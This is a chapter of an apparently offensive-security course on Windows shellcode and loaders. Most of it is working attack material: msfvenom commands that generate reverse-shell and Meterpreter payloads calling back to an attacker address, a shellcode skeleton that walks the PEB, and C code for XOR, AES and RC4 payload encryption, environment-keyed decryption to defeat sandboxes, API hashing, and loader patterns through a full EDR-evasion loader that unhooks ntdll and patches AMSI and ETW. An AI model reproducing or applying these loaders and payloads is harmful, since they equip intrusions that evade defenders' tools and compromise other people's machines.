# 11 - Shellcode & Loaders

## What Is Shellcode?

Shellcode is raw machine code - no PE headers, no imports, no loader. It's a blob of bytes that can execute at any memory address. The name comes from its original purpose: spawning a shell. Today it can do anything - download a beacon, inject into processes, dump credentials.

```
EXE/DLL:
  Has PE headers, import table, sections
  Needs the Windows loader to set it up
  Runs only from a properly loaded image

Shellcode:
  Raw instructions, no structure
  Resolves its own dependencies at runtime
  Runs from any memory address (position independent)
```

## Position-Independent Code (PIC)

Shellcode must be **position-independent** - it can't rely on being loaded at a specific address because the attacker doesn't control where it lands in memory.

**What makes code position-dependent (breaks as shellcode):**
```asm
; Absolute address - only works if loaded at a specific base
mov rax, 0x7FF6F0001234    ; hardcoded address
call rax

; Absolute data reference
lea rax, [0x7FF6F0005000]  ; hardcoded data address
```

**What makes code position-independent (works as shellcode):**
```asm
; RIP-relative addressing - works regardless of where the code is loaded
lea rax, [rip + 0x20]      ; address relative to current instruction
call rax

; Delta offset technique (x86)
call delta                  ; pushes next instruction's address onto stack
delta:
pop ebx                    ; ebx = address of this instruction
; Now ebx is a known reference point - calculate everything relative to it
```

On x86-64, RIP-relative addressing is native, so PIC is easier than on x86-32 where the delta offset technique was required.

### Rules for Writing PIC

1. **No global variables** - use stack or dynamically allocated memory
2. **No absolute addresses** - use RIP-relative addressing
3. **No import table** - resolve all APIs at runtime (walk PEB → find DLL → parse exports)
4. **No string literals in .rdata** - embed strings on the stack or inline
5. **No relocations** - everything must be self-contained

## Shellcode Generation

### msfvenom (Metasploit)

```bash
# Windows x64 reverse shell
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.10.1 LPORT=4444 -f c

# Meterpreter beacon (staged)
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.10.1 LPORT=4444 -f raw -o payload.bin

# Stageless meterpreter
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=10.10.10.1 LPORT=4444 -f raw -o payload.bin

# Output formats: c, csharp, python, raw, hex, base64, exe, dll, etc.
```

### Cobalt Strike

```
Attacks → Packages → Windows Executable (S)  → stageless beacon
Attacks → Packages → Payload Generator       → raw shellcode

Payloads → Stager      → small (~4KB), downloads full beacon
Payloads → Stageless   → full beacon embedded (~300KB)
```

### Donut

Converts .NET assemblies, EXEs, and DLLs into PIC shellcode:

```bash
# Convert a .NET EXE to shellcode
donut -i Rubeus.exe -o rubeus.bin

# With specific arguments
donut -i Seatbelt.exe -o seatbelt.bin -p "-group=all"

# Convert a DLL
donut -i payload.dll -o payload.bin -m DllMain
```

Donut handles all the PIC bootstrapping: it embeds a mini PE loader that resolves imports, processes relocations, and calls the entry point - all from shellcode.

### Custom Shellcode

Writing shellcode from scratch in assembly:

```asm
; x64 Windows shellcode skeleton
; 1. Find kernel32.dll base via PEB
; 2. Parse export table to find GetProcAddress and LoadLibraryA
; 3. Use those to resolve everything else

section .text
global _start

_start:
    ; Get PEB
    mov rax, gs:[0x60]          ; TEB->PEB

    ; Get PEB->Ldr
    mov rax, [rax + 0x18]       ; PEB->Ldr

    ; Get InMemoryOrderModuleList
    mov rax, [rax + 0x20]       ; Ldr->InMemoryOrderModuleList.Flink
    ; First entry = EXE
    mov rax, [rax]              ; Second = ntdll.dll
    mov rax, [rax]              ; Third = kernel32.dll
    mov rax, [rax + 0x20]       ; DllBase = kernel32 base address

    ; Now parse kernel32's export table to find GetProcAddress
    ; Then use GetProcAddress to find LoadLibraryA
    ; Then load ws2_32.dll for networking
    ; Then connect back to attacker
    ; ...
```

## Staged vs Stageless

### Staged

<div class="diagram"><div class="diagram-cap">Staged payload</div><div class="flow"><div class="node">Loader<span class="ns">your code</span></div><span class="arr">&#8594;</span><div class="node">Stager<span class="ns">~4 KB &middot; downloads the beacon from C2</span></div><span class="arr">&#8594;</span><div class="node hl">Full Beacon<span class="ns">~300 KB &middot; full C2 client</span></div></div></div>

**Pros:**
- Small initial payload (easier to deliver, less to encrypt/obfuscate)
- Beacon stays on server until needed

**Cons:**
- Network request during staging (detectable)
- If C2 is down, staging fails - no beacon
- Two-stage process = more opportunities for detection

### Stageless

<div class="diagram"><div class="diagram-cap">Stageless payload</div><div class="flow"><div class="node">Loader<span class="ns">your code</span></div><span class="arr">&#8594;</span><div class="node hl">Full Beacon<span class="ns">~300 KB &middot; embedded in the loader</span></div></div></div>

**Pros:**
- No staging network request
- Works even if C2 is temporarily down (beacon retries)
- One step - less complexity

**Cons:**
- Larger payload (more to encrypt, obfuscate, and deliver)
- Full beacon signature embedded in the loader

## Shellcode Encryption

Raw shellcode contains recognizable byte patterns that AV/EDR match. Encryption makes it unrecognizable until runtime.

### XOR Encryption

Simplest - each byte XORed with a key:

```c
// Encrypt (done offline, before deployment)
void xor_encrypt(unsigned char *data, size_t len, unsigned char *key, size_t key_len) {
    for (size_t i = 0; i < len; i++)
        data[i] ^= key[i % key_len];
}

// Decrypt (done at runtime in the loader)
// Same function - XOR is its own inverse
void xor_decrypt(unsigned char *data, size_t len, unsigned char *key, size_t key_len) {
    for (size_t i = 0; i < len; i++)
        data[i] ^= key[i % key_len];
}
```

**Single-byte XOR is trivially broken** - automated tools try all 256 keys. Use a multi-byte key:

```c
unsigned char key[] = { 0xDE, 0xAD, 0xBE, 0xEF, 0xCA, 0xFE };
xor_encrypt(shellcode, shellcode_len, key, sizeof(key));
```

### AES Encryption

Stronger - industry standard, no statistical weaknesses:

```c
#include <windows.h>
#include <bcrypt.h>
#pragma comment(lib, "bcrypt.lib")

void aes_decrypt(unsigned char *ciphertext, DWORD ct_len,
                 unsigned char *key, unsigned char *iv,
                 unsigned char *plaintext, DWORD *pt_len) {
    BCRYPT_ALG_HANDLE hAlg;
    BCRYPT_KEY_HANDLE hKey;

    BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_AES_ALGORITHM, NULL, 0);
    BCryptSetProperty(hAlg, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_CBC,
                      sizeof(BCRYPT_CHAIN_MODE_CBC), 0);
    BCryptGenerateSymmetricKey(hAlg, &hKey, NULL, 0, key, 32, 0);

    BCryptDecrypt(hKey, ciphertext, ct_len, NULL, iv, 16, plaintext, ct_len, pt_len, 0);

    BCryptDestroyKey(hKey);
    BCryptCloseAlgorithmProvider(hAlg, 0);
}
```

### RC4 Encryption

Often used because it's trivial to implement (no external library needed):

```c
void rc4(unsigned char *data, size_t len, unsigned char *key, size_t key_len) {
    unsigned char S[256];
    for (int i = 0; i < 256; i++) S[i] = i;

    int j = 0;
    for (int i = 0; i < 256; i++) {
        j = (j + S[i] + key[i % key_len]) % 256;
        unsigned char tmp = S[i]; S[i] = S[j]; S[j] = tmp;
    }

    int i = 0; j = 0;
    for (size_t n = 0; n < len; n++) {
        i = (i + 1) % 256;
        j = (j + S[i]) % 256;
        unsigned char tmp = S[i]; S[i] = S[j]; S[j] = tmp;
        data[n] ^= S[(S[i] + S[j]) % 256];
    }
}
```

## Environmental Keying

Derive the decryption key from the target environment so the payload only works on the intended target. On a sandbox or analyst's machine, wrong key → garbage shellcode → crash, not analysis.

```c
// Key = SHA256 of hostname + domain
char hostname[256], domain[256];
GetComputerNameA(hostname, &len);
GetEnvironmentVariableA("USERDOMAIN", domain, sizeof(domain));

char combined[512];
sprintf(combined, "%s_%s", hostname, domain);
SHA256(combined, strlen(combined), key);

// Decrypt shellcode with the derived key
aes_decrypt(encrypted_shellcode, sc_len, key, iv, shellcode, &pt_len);

// If wrong environment → wrong key → garbage → crash (not detection)
```

Other keying sources:
- **Username** - only works for a specific user
- **MAC address** - only works on a specific machine
- **Process name** - only works when injected into the right process
- **Time-based** - only works within a time window
- **File existence** - only works if a specific file exists (checks for target-specific software)

## String Obfuscation

Strings like `"VirtualAlloc"`, `"ntdll.dll"`, `"AmsiScanBuffer"` in your binary are IOCs. Hide them:

### Stack Strings

Build the string on the stack at runtime:

```c
// Instead of: char *s = "VirtualAlloc";
// Build it character by character:
char s[13];
s[0]='V'; s[1]='i'; s[2]='r'; s[3]='t'; s[4]='u'; s[5]='a';
s[6]='l'; s[7]='A'; s[8]='l'; s[9]='l'; s[10]='o'; s[11]='c'; s[12]=0;

// Compiler may optimize this back to a string - use volatile or separate statements
```

### Compile-Time Encryption

```cpp
// C++ template metaprogramming to encrypt strings at compile time
// Many open-source implementations exist (e.g., skCrypter, xorstr)

// Usage:
auto s = xorstr("VirtualAlloc");
// The string "VirtualAlloc" never appears in the binary
// It's XOR-encrypted at compile time and decrypted at runtime
```

### API Hashing

Replace string lookups with hash comparisons:

```c
// DJB2 hash
DWORD djb2(const char *str) {
    DWORD hash = 5381;
    int c;
    while ((c = *str++))
        hash = ((hash << 5) + hash) + c;
    return hash;
}

// Pre-computed at build time:
// djb2("VirtualAlloc")     = 0x91AFCA54
// djb2("GetProcAddress")   = 0x7802F749
// djb2("LoadLibraryA")     = 0x726774C

// At runtime - walk export table, hash each name, compare
FARPROC resolve_by_hash(HMODULE mod, DWORD target_hash) {
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)mod;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((BYTE*)mod + dos->e_lfanew);
    DWORD exp_rva = nt->OptionalHeader.DataDirectory[0].VirtualAddress;
    PIMAGE_EXPORT_DIRECTORY exp = (PIMAGE_EXPORT_DIRECTORY)((BYTE*)mod + exp_rva);

    DWORD *names = (DWORD*)((BYTE*)mod + exp->AddressOfNames);
    WORD *ordinals = (WORD*)((BYTE*)mod + exp->AddressOfNameOrdinals);
    DWORD *functions = (DWORD*)((BYTE*)mod + exp->AddressOfFunctions);

    for (DWORD i = 0; i < exp->NumberOfNames; i++) {
        char *name = (char*)((BYTE*)mod + names[i]);
        if (djb2(name) == target_hash)
            return (FARPROC)((BYTE*)mod + functions[ordinals[i]]);
    }
    return NULL;
}
```

## Loader Patterns

### Pattern 1: Basic (Caught Immediately)

```c
// VirtualAlloc + memcpy + direct call
void *mem = VirtualAlloc(NULL, sc_len, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
memcpy(mem, shellcode, sc_len);
((void(*)())mem)();
```

Problems: RWX memory, unencrypted shellcode on disk, direct call from unbacked memory.

### Pattern 2: Encrypted + Two-Stage Permissions

```c
// Decrypt → allocate RW → copy → flip to RX → execute
unsigned char key[] = { ... };
xor_decrypt(encrypted_sc, sc_len, key, sizeof(key));

void *mem = VirtualAlloc(NULL, sc_len, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
memcpy(mem, encrypted_sc, sc_len);

DWORD old;
VirtualProtect(mem, sc_len, PAGE_EXECUTE_READ, &old);

((void(*)())mem)();
```

Better: no RWX allocation, encrypted on disk. Still: direct call from unbacked memory, VirtualProtect RW→RX transition logged.

### Pattern 3: Callback Execution

Instead of calling the shellcode directly (which is suspicious), use a Windows API that accepts a callback:

```c
// These APIs call a function pointer you provide - your shellcode

// EnumDesktopsA
EnumDesktopsA(GetProcessWindowStation(), (DESKTOPENUMPROCA)mem, 0);

// EnumWindows
EnumWindows((WNDENUMPROC)mem, 0);

// EnumChildWindows
EnumChildWindows(GetDesktopWindow(), (WNDENUMPROC)mem, 0);

// CreateTimerQueueTimer
HANDLE hTimer, hQueue = CreateTimerQueue();
CreateTimerQueueTimer(&hTimer, hQueue, (WAITORTIMERCALLBACK)mem, NULL, 0, 0, 0);

// CertEnumSystemStore
CertEnumSystemStore(CERT_SYSTEM_STORE_CURRENT_USER, NULL, NULL, (PFN_CERT_ENUM_SYSTEM_STORE)mem);

// EnumResourceTypesA
EnumResourceTypesA(GetModuleHandle(NULL), (ENUMRESTYPEPROCA)mem, 0);
```

The call stack shows the callback was invoked by a legitimate Windows API - harder to flag than a direct call.

### Pattern 4: Fiber Execution

Convert the current thread to a fiber, create a new fiber pointing to shellcode, switch to it:

```c
ConvertThreadToFiber(NULL);
void *fiber = CreateFiber(0, (LPFIBER_START_ROUTINE)mem, NULL);
SwitchToFiber(fiber);
```

### Pattern 5: Syscall-Based Loader

Replace all API calls with direct or indirect syscalls to bypass user-mode hooks:

```c
// Instead of VirtualAlloc → NtAllocateVirtualMemory via syscall
// Instead of VirtualProtect → NtProtectVirtualMemory via syscall
// Instead of CreateThread → NtCreateThreadEx via syscall

PVOID base = NULL;
SIZE_T size = sc_len;
NtAllocateVirtualMemory_Syscall(GetCurrentProcess(), &base, 0, &size,
                                 MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
memcpy(base, shellcode, sc_len);

DWORD old;
NtProtectVirtualMemory_Syscall(GetCurrentProcess(), &base, &size, PAGE_EXECUTE_READ, &old);

HANDLE hThread;
NtCreateThreadEx_Syscall(&hThread, THREAD_ALL_ACCESS, NULL, GetCurrentProcess(),
                          base, NULL, FALSE, 0, 0, 0, NULL);
WaitForSingleObject(hThread, INFINITE);
```

### Pattern 6: Full Evasion Loader

Combines multiple techniques:

```c
// 1. Decrypt shellcode (AES, key derived from environment)
// 2. Unhook ntdll.dll (restore clean copy)
// 3. Bypass AMSI (patch AmsiScanBuffer)
// 4. Bypass ETW (patch EtwEventWrite)
// 5. Allocate memory via indirect syscall (NtAllocateVirtualMemory)
// 6. Write shellcode
// 7. Change permissions via indirect syscall (NtProtectVirtualMemory)
// 8. Execute via callback with spoofed call stack
// 9. Sleep obfuscation between beacon callbacks
```

Each layer addresses a specific detection:
- Encryption → static scanning
- Unhooking → user-mode hooks
- AMSI/ETW bypass → script/telemetry monitoring
- Indirect syscalls → hook bypass with clean call stack
- Callback execution → suspicious thread creation
- Sleep obfuscation → memory scanning during sleep

---

## Key Takeaways

1. Shellcode is raw PIC machine code - no PE structure, resolves dependencies at runtime
2. PIC requires RIP-relative addressing, no globals, no imports, and runtime API resolution via PEB walking
3. Staged shellcode downloads the beacon at runtime (small but noisy); stageless embeds it (large but self-contained)
4. Encryption (XOR/AES/RC4) defeats static signature matching - environmental keying defeats sandbox analysis
5. API hashing hides function names from static analysis - the hash replaces the string
6. Loaders progress from basic (VirtualAlloc + call) to advanced (syscalls + unhooking + callback + sleep obfuscation)
7. Callback execution through legitimate Windows APIs creates cleaner call stacks than direct function pointer calls
8. A production loader combines all layers because each one counters a different detection mechanism

---

[← Previous: 10 - AMSI & Script-Level Defenses](10-amsi.md) | [Next: 12 - Process Injection →](12-process-injection.md)
